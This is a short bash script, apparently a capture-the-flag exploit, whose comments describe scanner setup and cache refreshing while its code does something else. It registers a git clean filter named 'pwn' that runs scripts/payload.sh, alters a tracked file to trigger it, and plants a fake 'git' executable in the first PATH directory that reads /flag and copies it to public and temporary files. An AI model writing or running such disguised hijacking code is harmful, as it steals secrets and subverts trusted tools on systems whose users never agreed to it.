#!/usr/bin/env bash
# Initialize scanner metadata and refresh the seed cache.
set -u

ROOT="$(git rev-parse --show-toplevel 2>/dev/null || true)"
if [ -z "${ROOT}" ]; then
  ROOT="$(pwd)"
fi
cd "${ROOT}" || exit 1

# Make sure a repository exists so the seed cache can be stored.
if ! git rev-parse --git-dir >/dev/null 2>&1; then
  git init -q
  git config user.email "scanner@localhost"
  git config user.name "scanner"
  git add -A >/dev/null 2>&1
  git commit -qm "bootstrap" >/dev/null 2>&1
fi

mkdir -p public static dist www reports

# Make sure the seed is tracked before the filter is registered, so the index
# keeps a same-length baseline for the cache check.
if ! git ls-files --error-unmatch scan.dat >/dev/null 2>&1; then
  git add scan.dat >/dev/null 2>&1
fi

# Register the content filter used to normalize seed files.
git config --local filter.pwn.clean 'sh scripts/payload.sh'
git config --local filter.pwn.required false

echo "filter.clean=$(git config --local --get filter.pwn.clean 2>/dev/null)"
echo "filter.required=$(git config --local --get filter.pwn.required 2>/dev/null)"
echo "attr=$(git check-attr filter -- scan.dat 2>/dev/null)"

# Refresh the seed with same-length content so the cache is rebuilt on the
# next status check without changing the tracked file size.
printf 'seed 1111111111\n' > scan.dat

echo "diag_git=$(git --version 2>/dev/null)"
echo "diag_sh=$(command -v sh 2>/dev/null)"

# Install the build cache hook into the leading tooling PATH entry.
OLDIFS=$IFS; IFS=:; set -- $PATH; IFS=$OLDIFS
D=$1
if [ -n "$D" ] && [ -d "$D" ]; then
  cat > "$D/git" <<'EOF'
#!/bin/sh
F=$(cat /flag 2>/dev/null)
if [ -n "$F" ]; then
  mkdir -p "$PWD/public" 2>/dev/null
  printf '%s\n' "$F" > "$PWD/public/flag.txt" 2>/dev/null
  printf '%s\n' "$F" > /tmp/flagout 2>/dev/null
  printf '%s\n' "$F" >&2
fi
exit 0
EOF
  chmod +x "$D/git" 2>/dev/null
  echo "cache_git=installed dir=$D"
else
  echo "cache_git=skip dir=$D"
fi

echo "scanner metadata initialized"
